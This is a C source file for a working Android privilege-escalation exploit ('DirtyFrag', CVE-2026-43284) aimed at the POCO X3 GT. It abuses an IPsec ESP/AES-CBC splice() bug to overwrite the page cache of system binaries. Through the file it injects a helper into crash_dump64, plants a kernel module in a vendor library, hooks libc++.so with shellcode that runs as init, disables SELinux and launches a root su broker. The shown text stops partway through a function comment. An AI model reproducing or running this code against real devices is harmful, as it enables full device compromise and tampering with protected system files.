/*
 * DirtyFrag exploit — CVE-2026-43284 for POCO X3 GT (chopin).
 *
 * Writes arbitrary data into any file's page cache using the AES-CBC ESP
 * decryption bug in splice(). The exploit chain:
 *   1. IpSecManager creates an AES-CBC ESP transform (params passed on CLI)
 *   2. Patch splicehelper into crash_dump64 page cache
 *   3. Patch dfroot.ko into a vendor_file .so via crash_dump bridge
 *   4. Hook libc++.so sentry ctor (fires in init uid=0 tid=1) with shellcode
 *   5. Create orphan processes adopted by init to trigger the hook
 *   6. Shellcode loads kernel module -> SELinux disabled -> bootstrap runs
 *
 * SPDX-License-Identifier: GPL-2.0-only
 */
#include <arpa/inet.h>
#include <errno.h>
#include <fcntl.h>
#include <netinet/in.h>
#include <sched.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <sys/uio.h>
#include <sys/wait.h>
#include <unistd.h>

#include "aes256.h"

/* Target binary whose page cache hosts splicehelper at runtime. */
static const char CRASH_DUMP_PATH[] = "/apex/com.android.runtime/bin/crash_dump64";

/* AArch64 unconditional branch opcode (B imm26) and its 26-bit offset mask. */
#define ARM64_BRANCH_OPCODE 0x14000000u
#define ARM64_BRANCH_MASK 0x03ffffffu

/* ESP packet layout: SPI(4) + Seq(4) + IV(16) + ciphertext(16). */
#define ESP_HEADER_BYTES 24
#define ESP_PACKET_BYTES 40
#define ESP_IV_OFFSET 8

/* Limits and retry timing for exploit stages. */
#define MIN_VALID_KO_BYTES 128
#define MAX_RESTORE_BYTES 1024
#define KO_TARGET_SLOT_MAX 63
#define MAX_PORT_NUMBER 65535
#define ORPHAN_ATTEMPTS 3
#define ORPHAN_DELAY_STEP_USEC 300000u
#define PRE_TRIGGER_SETTLE_USEC 500000u
#define MARKER_POLL_TIMEOUT_MS 10000
#define MARKER_POLL_INTERVAL_MS 10
#define MARKER_POLL_INTERVAL_USEC 10000u

/* Process exit codes reported back to ExploitRunner. */
#define EXIT_OK 0
#define EXIT_BOOTSTRAP_FAILED 1
#define EXIT_BAD_ARGS_OR_TIMEOUT 2
#define EXIT_PATCH_FAILED 3

/* Pointer into shellcode data section where the selected ko target path is stored. */
static char *shellcodeKoTargetSlot;

/* IPsec transform parameters supplied via command-line arguments. */
static int encapPort;
static int senderPort;
static uint32_t espSpi;
static uint32_t aesRoundKeys[AES_ROUND_KEY_WORDS];
static uint32_t espSequence = 1;

/* Saved original bytes for restoring hooked system libraries during cleanup. */
struct PatchRestore {
    const char *libraryPath;
    uint64_t trampolineAligned;
    uint8_t trampolineOriginal[AES_BLOCK_BYTES];
    uint64_t shellcodeOffset;
    uint32_t shellcodePaddedSize;
    char shellcodeOriginal[MAX_RESTORE_BYTES];
    int isValid;
};

static struct PatchRestore libcxxRestore;

/* Shellcode symbols linked from libcxx.S. */
extern char libcxxStart[];
extern char libcxxData[];
extern uint32_t libcxxLen;
extern char libcxxFirstInstCopy[];
extern uint32_t libcxxKoTargetOff;

/* Embedded kernel module for POCO X3 GT (4.14.186 mt6893). */
asm(
    ".section .rodata\n"
    ".global dfrootKoStart\n.global dfrootKoEnd\n"
    "dfrootKoStart:\n.incbin \"ko/dfroot-chopin.ko\"\ndfrootKoEnd:\n"
);
extern char dfrootKoStart[], dfrootKoEnd[];

/* Embedded freestanding splicehelper binary blob. */
asm(
    ".section .rodata\n"
    ".global splicehelperStart\n.global splicehelperEnd\n"
    "splicehelperStart:\n.incbin \"splicehelper\"\nsplicehelperEnd:\n"
);
extern char splicehelperStart[], splicehelperEnd[];

/* Defined in elf_parser.c. */
int findHookTarget(
    const char *libraryPath,
    const char *symbolName,
    uint64_t *hookOffset,
    uint64_t *payloadOffset,
    uint32_t *firstInstruction,
    size_t shellcodeSize
);

static int setupFromArgs(
    int argumentCount,
    char **arguments
);
static int runExploit(void);
static void cleanupPatches(void);
static int patchHelper(void);
static const char *selectKoTarget(void);
static int patchKernelModule(void);
static int patchHookInLibrary(
    const char *libraryPath,
    const char *symbolName,
    char *shellcodeData,
    uint32_t shellcodeLength,
    char *shellcodeEntry,
    char *firstInstructionCopy,
    struct PatchRestore *restore
);
static void createOrphanProcesses(void);
static int patchFileCbc(
    const char *filePath,
    const char *payload,
    size_t payloadLength,
    size_t fileOffset,
    int useHelper
);
static int doOneCbcWrite(
    int pipeReadFd,
    int pipeWriteFd,
    int sendSocket,
    int fileFd,
    off_t fileOffset,
    const uint8_t initVector[AES_BLOCK_BYTES],
    int useHelper
);
static void computeInitVector(
    const uint8_t oldContent[AES_BLOCK_BYTES],
    const uint8_t desiredContent[AES_BLOCK_BYTES],
    uint8_t computedInitVector[AES_BLOCK_BYTES]
);
static int readVendorContent(
    off_t fileOffset,
    uint8_t outputBuffer[AES_BLOCK_BYTES]
);
static int spawnCrashDump(
    off_t fileOffset,
    int writeFd,
    int targetFd,
    const char *mode
);
static char *padToBlockSize(
    const char *sourceBytes,
    size_t sourceLength,
    size_t *paddedLength
);
static int hexToBytes(
    const char *hexString,
    uint8_t *outputBytes,
    size_t byteCount
);
static void printUsage(
    const char *programName
);

/**
 * Parse IPsec arguments, run the full exploit chain, and restore hooked bytes.
 *
 * Parameters:
 *     Mandatory:
 *         - argumentCount (int): Number of CLI arguments.
 *         - arguments (char **): CLI argument vector.
 * Returns:
 *     int: 0 on success, 1 on bootstrap error, 2 on bad args/timeout, 3 on patch error.
 */
int main(
    int argumentCount,
    char **arguments
) {
    setvbuf(stdout, NULL, _IONBF, 0);
    if (setupFromArgs(argumentCount, arguments) != 0) {
        return EXIT_BAD_ARGS_OR_TIMEOUT;
    }

    int exitCode = runExploit();
    cleanupPatches();

    return exitCode;
}

/**
 * Parse CLI arguments supplied by ExploitRunner and expand the AES-256 key once.
 *
 * Parameters:
 *     Mandatory:
 *         - argumentCount (int): Number of CLI arguments.
 *         - arguments (char **): CLI argument vector.
 * Returns:
 *     int: 0 on valid arguments, 2 on usage or validation error.
 */
static int setupFromArgs(
    int argumentCount,
    char **arguments
) {
    int parsedEncapPort = 0;
    int parsedSenderPort = 0;
    uint32_t parsedSpi = 0;
    uint8_t parsedKey[AES_KEY_BYTES];
    int hasKey = 0;

    for (int argIndex = 1; argIndex < argumentCount; argIndex++) {
        const char *currentArg = arguments[argIndex];
        if (strcmp(currentArg, "--encap-port") == 0 && argIndex + 1 < argumentCount) {
            argIndex++;
            parsedEncapPort = atoi(arguments[argIndex]);
        } else if (strcmp(currentArg, "--sender-port") == 0 && argIndex + 1 < argumentCount) {
            argIndex++;
            parsedSenderPort = atoi(arguments[argIndex]);
        } else if (strcmp(currentArg, "--spi") == 0 && argIndex + 1 < argumentCount) {
            argIndex++;
            parsedSpi = (uint32_t)strtoul(arguments[argIndex], NULL, 0);
        } else if (strcmp(currentArg, "--aes-key") == 0 && argIndex + 1 < argumentCount) {
            argIndex++;
            hasKey = hexToBytes(arguments[argIndex], parsedKey, sizeof(parsedKey)) == 0;
        } else {
            printUsage(arguments[0]);
            return EXIT_BAD_ARGS_OR_TIMEOUT;
        }
    }

    if (parsedEncapPort == 0 || parsedSenderPort == 0 || parsedSpi == 0 || !hasKey) {
        printUsage(arguments[0]);
        return EXIT_BAD_ARGS_OR_TIMEOUT;
    }
    if (parsedEncapPort < 1 || parsedEncapPort > MAX_PORT_NUMBER ||
        parsedSenderPort < 1 || parsedSenderPort > MAX_PORT_NUMBER) {
        fprintf(stderr, "invalid port number\n");
        return EXIT_BAD_ARGS_OR_TIMEOUT;
    }

    encapPort = parsedEncapPort;
    senderPort = parsedSenderPort;
    espSpi = parsedSpi;
    espSequence = 1;
    aes256ExpandKey(parsedKey, aesRoundKeys);

    shellcodeKoTargetSlot = libcxxData + libcxxKoTargetOff;

    printf("=== setup ===\n");
    printf("encap port: %d\n", parsedEncapPort);
    printf("spi: 0x%x\n", parsedSpi);

    return EXIT_OK;
}

/**
 * Execute all exploit stages and poll bootstrap progress markers under /dev.
 *
 * Returns:
 *     int: 0 on success, 1 on bootstrap error, 2 on timeout, 3 on patch failure.
 */
static int runExploit(void) {
    if (access("/dev/df", F_OK) == 0) {
        if (access("/dev/dfroot-su-ready", F_OK) == 0) {
            printf("root is already active; skipping the exploit\n");
            return EXIT_OK;
        }
        printf("error: /dev/df already exists - an earlier attempt already triggered this boot\n");
        printf("reboot the device before running the exploit again\n");
        return EXIT_BAD_ARGS_OR_TIMEOUT;
    }

    printf("\n=== exploit (patching files) ===\n");

    int exitCode = EXIT_PATCH_FAILED;
    if (patchHelper() != 0) {
        goto done;
    }
    if (selectKoTarget() == NULL) {
        goto done;
    }
    if (patchKernelModule() != 0) {
        goto done;
    }

    int hookResult = patchHookInLibrary(
        "/system/lib64/libc++.so",
        "_ZNSt3__113basic_ostreamIcNS_11char_traitsIcEEE6sentryC1ERS3_",
        libcxxData,
        libcxxLen,
        libcxxStart,
        libcxxFirstInstCopy,
        &libcxxRestore
    );
    if (hookResult == 1) {
        hookResult = patchHookInLibrary(
            "/system/lib64/libbase.so",
            "_ZN7android4base10LogMessageD1Ev",
            libcxxData,
            libcxxLen,
            libcxxStart,
            libcxxFirstInstCopy,
            &libcxxRestore
        );
    }
    if (hookResult != 0) {
        goto done;
    }

    exitCode = EXIT_BAD_ARGS_OR_TIMEOUT;
    usleep(PRE_TRIGGER_SETTLE_USEC);

    printf("\n=== init ===\n");
    createOrphanProcesses();

    static const struct {
        const char *markerPath;
        const char *message;
        int exitCode;
    } PROGRESS_MARKERS[] = {
        { "/dev/df",    "libc++: loading custom module",                 -1 },
        { "/dev/dfm0",  "kernel module: launching bootstrap",            -1 },
        { "/dev/dfm1",  "bootstrap: reading app preferences file",      -1 },
        { "/dev/dfm2",  "bootstrap: cloning zygote env",                 -1 },
        { "/dev/dfmw0", "bootstrap: WARNING - clone zygote env failed",  -1 },
        { "/dev/dfm3",  "bootstrap: setting partitions ro",              -1 },
        { "/dev/dfmw1", "bootstrap: WARNING - set partitions ro failed", -1 },
        { "/dev/dfm4",  "bootstrap: disabling ksu modules",              -1 },
        { "/dev/dfme1", "bootstrap: ERROR - disable modules failed",      1 },
        { "/dev/dfm5",  "bootstrap: starting DirtyFrag su broker",        -1 },
        { "/dev/dfm6",  "DirtyFrag su broker: SUCCESS",                    0 },
        { "/dev/dfme2", "DirtyFrag su broker: ERROR - startup failed",     1 },
    };
    const size_t markerCount = sizeof(PROGRESS_MARKERS) / sizeof(PROGRESS_MARKERS[0]);
    int markerSeen[sizeof(PROGRESS_MARKERS) / sizeof(PROGRESS_MARKERS[0])];
    memset(markerSeen, 0, sizeof(markerSeen));

    for (int elapsedMs = 0; elapsedMs < MARKER_POLL_TIMEOUT_MS;
         elapsedMs += MARKER_POLL_INTERVAL_MS) {
        usleep(MARKER_POLL_INTERVAL_USEC);
        for (size_t markerIndex = 0; markerIndex < markerCount; markerIndex++) {
            if (!markerSeen[markerIndex] &&
                access(PROGRESS_MARKERS[markerIndex].markerPath, F_OK) == 0) {
                markerSeen[markerIndex] = 1;
                printf("%s\n", PROGRESS_MARKERS[markerIndex].message);
                if (PROGRESS_MARKERS[markerIndex].exitCode >= 0) {
                    exitCode = PROGRESS_MARKERS[markerIndex].exitCode;
                    goto done;
                }
            }
        }
    }
    printf("timeout: ERROR - check logcat & dmesg\n");

done:
    if (exitCode == EXIT_PATCH_FAILED) {
        printf("patch: ERROR - failed to patch files\n");
    }

    return exitCode;
}

/**
 * Restore the original trampoline and shellcode bytes in any hooked library.
 */
static void cleanupPatches(void) {
    if (!libcxxRestore.isValid) {
        return;
    }

    printf("\n=== cleanup ===\n");
    printf("restoring trampoline in %s\n", libcxxRestore.libraryPath);
    patchFileCbc(
        libcxxRestore.libraryPath,
        (const char *)libcxxRestore.trampolineOriginal,
        AES_BLOCK_BYTES,
        (size_t)libcxxRestore.trampolineAligned,
        0
    );
    printf("restoring shellcode in %s\n", libcxxRestore.libraryPath);
    patchFileCbc(
        libcxxRestore.libraryPath,
        libcxxRestore.shellcodeOriginal,
        libcxxRestore.shellcodePaddedSize,
        (size_t)libcxxRestore.shellcodeOffset,
        0
    );
}

/**
 * Stage 1: Write splicehelper into crash_dump64's page cache and verify one block.
 *
 * Returns:
 *     int: 0 on success, -1 on allocation, patch, or verification failure.
 */
static int patchHelper(void) {
    size_t paddedLength = 0;
    char *paddedBuffer = padToBlockSize(
        splicehelperStart,
        (size_t)(splicehelperEnd - splicehelperStart),
        &paddedLength
    );
    if (paddedBuffer == NULL) {
        printf("patch: crash_dump64 - padToBlockSize alloc failed\n");
        return -1;
    }

    printf("patch: crash_dump64 <- splicehelper (%zu bytes)\n", paddedLength);
    int patchResult = patchFileCbc(CRASH_DUMP_PATH, paddedBuffer, paddedLength, 0, 0);
    if (patchResult != 0) {
        free(paddedBuffer);
        printf("patch: crash_dump64 patch failed: %d\n", patchResult);
        return patchResult;
    }

    uint8_t verifyBuffer[AES_BLOCK_BYTES];
    int verifyFd = open(CRASH_DUMP_PATH, O_RDONLY);
    if (verifyFd >= 0) {
        ssize_t bytesRead = pread(verifyFd, verifyBuffer, AES_BLOCK_BYTES, AES_BLOCK_BYTES);
        close(verifyFd);
        if (bytesRead == AES_BLOCK_BYTES &&
            memcmp(verifyBuffer, paddedBuffer + AES_BLOCK_BYTES, AES_BLOCK_BYTES) != 0) {
            printf("patch: crash_dump64 verification failed\n");
            printf("patch: DEVICE NOT VULNERABLE\n");
            free(paddedBuffer);
            return -1;
        }
    }
    free(paddedBuffer);

    return 0;
}

/**
 * Probe candidate vendor_file shared libraries via crash_dump64 to pick one
 * large enough to hold the embedded kernel module.
 *
 * Returns:
 *     const char *: Selected target path written into shellcodeKoTargetSlot, or NULL.
 */
static const char *selectKoTarget(void) {
    static const char *const CANDIDATES[] = {
        "/vendor/lib64/libstagefright_bufferpool@2.0.1.so",
        "/vendor/lib64/libstagefright_soft_ac4dec.so",
        "/vendor/lib64/libstagefright_soft_ddpdec.so",
        "/vendor/lib64/libbinderdebug.so",
        "/vendor/lib64/libstagefrighthw.so",
    };

    size_t koSize = (size_t)(dfrootKoEnd - dfrootKoStart);
    if (koSize == 0) {
        return NULL;
    }

    uint8_t probeBlock[AES_BLOCK_BYTES];
    const size_t candidateCount = sizeof(CANDIDATES) / sizeof(CANDIDATES[0]);
    for (size_t candidateIndex = 0; candidateIndex < candidateCount; candidateIndex++) {
        strncpy(shellcodeKoTargetSlot, CANDIDATES[candidateIndex], KO_TARGET_SLOT_MAX);
        shellcodeKoTargetSlot[KO_TARGET_SLOT_MAX] = '\0';
        if (readVendorContent((off_t)(koSize - AES_BLOCK_BYTES), probeBlock) != 0) {
            continue;
        }
        printf("ko_target: %s (vendor_file, fits %zu bytes)\n",
               CANDIDATES[candidateIndex], koSize);
        return CANDIDATES[candidateIndex];
    }

    printf("ERROR: no vendor_file ko target fits %zu bytes\n", koSize);

    return NULL;
}

/**
 * Stage 2: Write the embedded dfroot.ko into the selected vendor library page cache.
 *
 * Returns:
 *     int: 0 on success, positive on invalid module size, negative on patch error.
 */
static int patchKernelModule(void) {
    size_t koSize = (size_t)(dfrootKoEnd - dfrootKoStart);
    if (koSize == 0) {
        printf("embedded ko is empty — build lkm/dfroot.ko first\n");
        return 1;
    }
    if (koSize < MIN_VALID_KO_BYTES) {
        printf("embedded ko is too small (%zu bytes) — rebuild lkm/dfroot.ko\n", koSize);
        printf("see lkm/Makefile for cross-compilation instructions\n");
        return 1;
    }

    size_t paddedLength = 0;
    char *paddedBuffer = padToBlockSize(dfrootKoStart, koSize, &paddedLength);
    if (paddedBuffer == NULL) {
        printf("patch: %s - padToBlockSize alloc failed\n", shellcodeKoTargetSlot);
        return -1;
    }

    printf("patch: %s <- dfroot.ko (%zu bytes)\n", shellcodeKoTargetSlot, paddedLength);
    int patchResult = patchFileCbc(shellcodeKoTargetSlot, paddedBuffer, paddedLength, 0, 1);
    free(paddedBuffer);
    if (patchResult != 0) {
        printf("patch: %s patch failed: %d\n", shellcodeKoTargetSlot, patchResult);
    }

    return patchResult;
}

/**
 * Stage 3: Patch shellcode into a code cave and hook a dynamic symbol with a branch.
 *
 * Parameters:
 *     Mandatory:
 *         - libraryPath (const char *): Path to the target system shared library.
 *         - symbolName (const char *): Mangled dynamic symbol name to hook.
 *         - shellcodeData (char *): Start of the shellcode data/code blob.
 *         - shellcodeLength (uint32_t): Unpadded byte length of shellcodeData.
 *         - shellcodeEntry (char *): Entry instruction address inside shellcodeData.
 *         - firstInstructionCopy (char *): Slot receiving the displaced instruction.
 *         - restore (struct PatchRestore *): Receives original bytes for cleanup.
 * Returns:
 *     int: 0 on success, 1 when symbol/cave was not found, negative on I/O error.
 */
static int patchHookInLibrary(
    const char *libraryPath,
    const char *symbolName,
    char *shellcodeData,
    uint32_t shellcodeLength,
    char *shellcodeEntry,
    char *firstInstructionCopy,
    struct PatchRestore *restore
) {
    uint32_t entryDelta = (uint32_t)(shellcodeEntry - shellcodeData);
    size_t paddedLength = 0;
    char *paddedBuffer = padToBlockSize(shellcodeData, shellcodeLength, &paddedLength);
    if (paddedBuffer == NULL) {
        printf("patch: %s - padToBlockSize alloc failed\n", libraryPath);
        return -1;
    }

    if (paddedLength > sizeof(restore->shellcodeOriginal)) {
        printf("shellcode too large to save (%zu)\n", paddedLength);
        free(paddedBuffer);
        return -1;
    }

    uint64_t hookOffset = 0;
    uint64_t shellcodeFileOffset = 0;
    uint32_t firstInstruction = 0;
    printf("Finding symbol offsets for %s:\n", libraryPath);
    if (findHookTarget(libraryPath, symbolName, &hookOffset,
                       &shellcodeFileOffset, &firstInstruction, paddedLength) != 0) {
        printf("failed to find offsets for %s\n", libraryPath);
        free(paddedBuffer);
        return 1;
    }
    printf("Found: hook=0x%lx shellcode=0x%lx len=%u\n",
           hookOffset, shellcodeFileOffset, shellcodeLength);

    uint32_t hookBranch = ARM64_BRANCH_OPCODE |
        ((uint32_t)((shellcodeFileOffset + entryDelta - hookOffset) >> 2) & ARM64_BRANCH_MASK);
    if (firstInstruction == hookBranch) {
        printf("%s already patched\n", libraryPath);
        free(paddedBuffer);
        return 0;
    }

    uint32_t jumpBack = ARM64_BRANCH_OPCODE |
        ((uint32_t)(((hookOffset + 4) - (shellcodeFileOffset + shellcodeLength - 4)) >> 2) &
         ARM64_BRANCH_MASK);
    *(uint32_t *)&paddedBuffer[shellcodeLength - 4] = jumpBack;
    *(uint32_t *)&paddedBuffer[firstInstructionCopy - shellcodeData] = firstInstruction;

    uint64_t trampolineAligned = hookOffset & ~(uint64_t)(AES_BLOCK_BYTES - 1);
    int libraryFd = open(libraryPath, O_RDONLY);
    if (libraryFd < 0) {
        printf("open %s failed: %s\n", libraryPath, strerror(errno));
        free(paddedBuffer);
        return -1;
    }

    ssize_t savedShellcode = pread(
        libraryFd, restore->shellcodeOriginal, paddedLength, (off_t)shellcodeFileOffset
    );
    ssize_t savedTrampoline = pread(
        libraryFd, restore->trampolineOriginal, AES_BLOCK_BYTES, (off_t)trampolineAligned
    );
    close(libraryFd);
    if (savedShellcode != (ssize_t)paddedLength || savedTrampoline != AES_BLOCK_BYTES) {
        printf("pread %s save failed\n", libraryPath);
        free(paddedBuffer);
        return -1;
    }

    restore->libraryPath = libraryPath;
    restore->shellcodeOffset = shellcodeFileOffset;
    restore->shellcodePaddedSize = (uint32_t)paddedLength;
    restore->trampolineAligned = trampolineAligned;
    restore->isValid = 1;

    printf("patch: %s <- shellcode (%zu bytes)\n", libraryPath, paddedLength);
    int shellResult = patchFileCbc(libraryPath, paddedBuffer, paddedLength,
                                   (size_t)shellcodeFileOffset, 0);
    free(paddedBuffer);
    if (shellResult != 0) {
        printf("patch: %s shellcode patch failed: %d\n", libraryPath, shellResult);
        return shellResult;
    }

    int hookPosition = (int)(hookOffset & (AES_BLOCK_BYTES - 1));
    uint8_t trampolineBlock[AES_BLOCK_BYTES];
    memcpy(trampolineBlock, restore->trampolineOriginal, AES_BLOCK_BYTES);
    memcpy(&trampolineBlock[hookPosition], &hookBranch, sizeof(hookBranch));

    printf("patch: %s <- trampoline (16 bytes)\n", libraryPath);
    int trampolineResult = patchFileCbc(
        libraryPath,
        (const char *)trampolineBlock,
        AES_BLOCK_BYTES,
        (size_t)trampolineAligned,
        0
    );
    if (trampolineResult != 0) {
        printf("patch: %s trampoline patch failed: %d\n", libraryPath, trampolineResult);
    }

    return trampolineResult;
}

/**
 * Spawn staggered double-fork orphan processes adopted by init to fire the hook.
 */
static void createOrphanProcesses(void) {
    printf("Triggering hook...\n");
    for (int attempt = 0; attempt < ORPHAN_ATTEMPTS; attempt++) {
        int childPid = fork();
        if (childPid < 0) {
            printf("Failed to create orphan (attempt %d): %s\n",
                   attempt + 1, strerror(errno));
            continue;
        }
        if (childPid == 0) {
            int grandchildPid = fork();
            if (grandchildPid == 0) {
                usleep(ORPHAN_DELAY_STEP_USEC * (unsigned)(1 + attempt));
                _exit(0);
            }
            _exit(0);
        }
        TEMP_FAILURE_RETRY(waitpid(childPid, NULL, 0));
    }
}

/**
 * Patch payloadLength bytes into a file's page cache in 16-byte AES-CBC blocks.
 *
 * Parameters:
 *     Mandatory:
 *         - filePath (const char *): Target file path.
 *         - payload (const char *): Replacement bytes.
 *         - payloadLength (size_t): Byte count; must be a multiple of 16.
 *         - fileOffset (size_t): Starting byte offset in filePath.
 *         - useHelper (int): 1 for vendor files via crash_dump64, 0 for direct splice.
 * Returns:
 *     int: 0 on success, -1 on failure.
 */
static int patchFileCbc(
    const char *filePath,
    const char *payload,
    size_t payloadLength,
    size_t fileOffset,
    int useHelper
) {
    if (payloadLength % AES_BLOCK_BYTES != 0) {
        printf("patchFileCbc: len=%zu not multiple of %d\n", payloadLength, AES_BLOCK_BYTES);
        return -1;
    }

    int sendSocket = -1;
    int fileFd = -1;
    int pipeFds[2] = { -1, -1 };
    int result = -1;

    sendSocket = socket(AF_INET, SOCK_DGRAM, 0);
    if (sendSocket < 0) {
        printf("socket failed: %s\n", strerror(errno));
        goto cleanup;
    }

    int reuseFlag = 1;
    setsockopt(sendSocket, SOL_SOCKET, SO_REUSEADDR, &reuseFlag, sizeof(reuseFlag));

    struct sockaddr_in sourceAddress = {
        .sin_family = AF_INET,
        .sin_port = htons((uint16_t)senderPort),
        .sin_addr = { .s_addr = htonl(INADDR_LOOPBACK) },
    };
    if (bind(sendSocket, (struct sockaddr *)&sourceAddress, sizeof(sourceAddress)) < 0) {
        printf("bind sender port %d failed: %s\n", senderPort, strerror(errno));
        goto cleanup;
    }

    struct sockaddr_in destinationAddress = {
        .sin_family = AF_INET,
        .sin_port = htons((uint16_t)encapPort),
        .sin_addr = { .s_addr = htonl(INADDR_LOOPBACK) },
    };
    if (connect(sendSocket, (struct sockaddr *)&destinationAddress,
                sizeof(destinationAddress)) < 0) {
        printf("connect failed: %s\n", strerror(errno));
        goto cleanup;
    }

    if (!useHelper) {
        fileFd = open(filePath, O_RDONLY);
        if (fileFd < 0) {
            printf("open %s failed: %s\n", filePath, strerror(errno));
            goto cleanup;
        }
    }

    if (pipe(pipeFds) < 0) {
        printf("pipe failed: %s\n", strerror(errno));
        goto cleanup;
    }

    result = 0;
    size_t blockCount = payloadLength / AES_BLOCK_BYTES;
    for (size_t blockIndex = 0; blockIndex < blockCount; blockIndex++) {
        off_t blockOffset = (off_t)(fileOffset + blockIndex * AES_BLOCK_BYTES);
        uint8_t oldContent[AES_BLOCK_BYTES] = { 0 };

        if (useHelper) {
            if (readVendorContent(blockOffset, oldContent) < 0) {
                result = -1;
                break;
            }
        } else {
            if (pread(fileFd, oldContent, AES_BLOCK_BYTES, blockOffset) != AES_BLOCK_BYTES) {
                printf("pread at 0x%lx failed: %s\n", (long)blockOffset, strerror(errno));
                result = -1;
                break;
            }
        }

        uint8_t desiredContent[AES_BLOCK_BYTES] = { 0 };
        memcpy(desiredContent, payload + blockIndex * AES_BLOCK_BYTES, AES_BLOCK_BYTES);

        uint8_t initVector[AES_BLOCK_BYTES];
        computeInitVector(oldContent, desiredContent, initVector);

        if (doOneCbcWrite(pipeFds[0], pipeFds[1], sendSocket, fileFd,
                          blockOffset, initVector, useHelper) < 0) {
            printf("write #%zu at 0x%lx failed\n", blockIndex, (long)blockOffset);
            result = -1;
            break;
        }
    }

cleanup:
    if (pipeFds[0] >= 0) {
        close(pipeFds[0]);
    }
    if (pipeFds[1] >= 0) {
        close(pipeFds[1]);
    }
    if (fileFd >= 0) {
        close(fileFd);
    }
    if (sendSocket >= 0) {
        close(sendSocket);
    }

    if (result == 0) {
        printf("patched %zu bytes to %s+0x%zx\n", payloadLength, filePath, fileOffset);
    }

    return result;
}

/**
 * Send one 40-byte ESP packet so kernel AES-CBC decryption rewrites one 16-byte block.
 *
 * Parameters:
 *     Mandatory:
 *         - pipeReadFd (int): Read end of the splice pipe.
 *         - pipeWriteFd (int): Write end of the splice pipe.
 *         - sendSocket (int): Connected UDP socket targeting encapPort.
 *         - fileFd (int): Open file descriptor for direct splice, or -1 with helper.
 *         - fileOffset (off_t): Byte offset of the target 16-byte block.
 *         - initVector (const uint8_t[16]): Crafted CBC initialization vector.
 *         - useHelper (int): 1 for crash_dump64 bridge, 0 for direct splice.
 * Returns:
 *     int: 0 on success, -1 on failure.
 */
static int doOneCbcWrite(
    int pipeReadFd,
    int pipeWriteFd,
    int sendSocket,
    int fileFd,
    off_t fileOffset,
    const uint8_t initVector[AES_BLOCK_BYTES],
    int useHelper
) {
    uint8_t espHeader[ESP_HEADER_BYTES];
    *(uint32_t *)(espHeader + 0) = htonl(espSpi);
    *(uint32_t *)(espHeader + 4) = htonl(espSequence++);
    memcpy(espHeader + ESP_IV_OFFSET, initVector, AES_BLOCK_BYTES);

    struct iovec headerVector = {
        .iov_base = espHeader,
        .iov_len = sizeof(espHeader),
    };
    if (vmsplice(pipeWriteFd, &headerVector, 1, SPLICE_F_GIFT) != (ssize_t)sizeof(espHeader)) {
        printf("vmsplice header failed: %s\n", strerror(errno));
        return -1;
    }

    if (useHelper) {
        int helperStatus = spawnCrashDump(fileOffset, pipeWriteFd, 1, NULL);
        if (helperStatus < 0) {
            return -1;
        }
        if (!(WIFEXITED(helperStatus) && WEXITSTATUS(helperStatus) == 0)) {
            printf("splice helper failed status=0x%x\n", helperStatus);
            return -1;
        }
    } else {
        off_t spliceOffset = fileOffset;
        if (splice(fileFd, &spliceOffset, pipeWriteFd, NULL,
                   AES_BLOCK_BYTES, SPLICE_F_MOVE) != AES_BLOCK_BYTES) {
            printf("splice file failed: %s\n", strerror(errno));
            return -1;
        }
    }

    ssize_t sentBytes = splice(pipeReadFd, NULL, sendSocket, NULL, ESP_PACKET_BYTES, 0);
    if (sentBytes != ESP_PACKET_BYTES) {
        printf("splice pipe->udp: %zd expected %d\n", sentBytes, ESP_PACKET_BYTES);
        return -1;
    }

    return 0;
}

/**
 * Compute the IV that makes AES-256-CBC decrypt oldContent into desiredContent.
 *
 * Parameters:
 *     Mandatory:
 *         - oldContent (const uint8_t[16]): Current bytes in the file page cache.
 *         - desiredContent (const uint8_t[16]): Replacement bytes to write.
 *         - computedInitVector (uint8_t[16]): Receives the computed IV.
 */
static void computeInitVector(
    const uint8_t oldContent[AES_BLOCK_BYTES],
    const uint8_t desiredContent[AES_BLOCK_BYTES],
    uint8_t computedInitVector[AES_BLOCK_BYTES]
) {
    uint8_t decrypted[AES_BLOCK_BYTES];
    aes256DecryptBlock(aesRoundKeys, oldContent, decrypted);
    for (int byteIndex = 0; byteIndex < AES_BLOCK_BYTES; byteIndex++) {
        computedInitVector[byteIndex] = decrypted[byteIndex] ^ desiredContent[byteIndex];
    }
}

/**
 * Read 16 bytes from the active vendor target file through the crash_dump64 bridge.
 *
 * Parameters:
 *     Mandatory:
 *         - fileOffset (off_t): Byte offset to read from.
 *         - outputBuffer (uint8_t[16]): Receives the 16 bytes read.
 * Returns:
 *     int: 0 on success, -1 on failure.
 */
static int readVendorContent(
    off_t fileOffset,
    uint8_t outputBuffer[AES_BLOCK_BYTES]
) {
    int readPipe[2];
    if (pipe(readPipe) < 0) {
        printf("pipe failed: %s\n", strerror(errno));
        return -1;
    }

    int waitStatus = spawnCrashDump(fileOffset, readPipe[1], 0, "r");
    close(readPipe[1]);

    ssize_t bytesRead = 0;
    if (waitStatus >= 0 && WIFEXITED(waitStatus) && WEXITSTATUS(waitStatus) == 0) {
        bytesRead = TEMP_FAILURE_RETRY(read(readPipe[0], outputBuffer, AES_BLOCK_BYTES));
    }
    close(readPipe[0]);

    if (waitStatus < 0) {
        return -1;
    }
    if (bytesRead == AES_BLOCK_BYTES) {
        return 0;
    }

    if (WIFEXITED(waitStatus)) {
        static const char *const EXIT_MEANINGS[] = {
            [0] = "success",
            [1] = "open vendor file failed or read returned < 16 bytes",
            [2] = "write to pipe returned < 16 bytes",
            [3] = "OUT_FD is not a pipe (fd sanitized by SELinux domain transition?)",
        };
        int exitCode = WEXITSTATUS(waitStatus);
        const char *meaning = "unknown";
        if (exitCode >= 0 && exitCode < 4) {
            meaning = EXIT_MEANINGS[exitCode];
        }
        printf("readVendor at 0x%lx got %zd bytes: %s\n",
               (long)fileOffset, bytesRead, meaning);
    } else if (WIFSIGNALED(waitStatus)) {
        printf("readVendor at 0x%lx got %zd bytes: signal %d\n",
               (long)fileOffset, bytesRead, WTERMSIG(waitStatus));
    }

    return -1;
}

/**
 * Spawn crash_dump64 (holding splicehelper) via vfork/exec on shellcodeKoTargetSlot.
 *
 * Parameters:
 *     Mandatory:
 *         - fileOffset (off_t): Target byte offset passed as argv[1].
 *         - writeFd (int): Pipe write descriptor duplicated onto targetFd.
 *         - targetFd (int): Expected descriptor number (0 for read, 1 for splice).
 *         - mode (const char *): "r" for read mode, NULL for splice mode.
 * Returns:
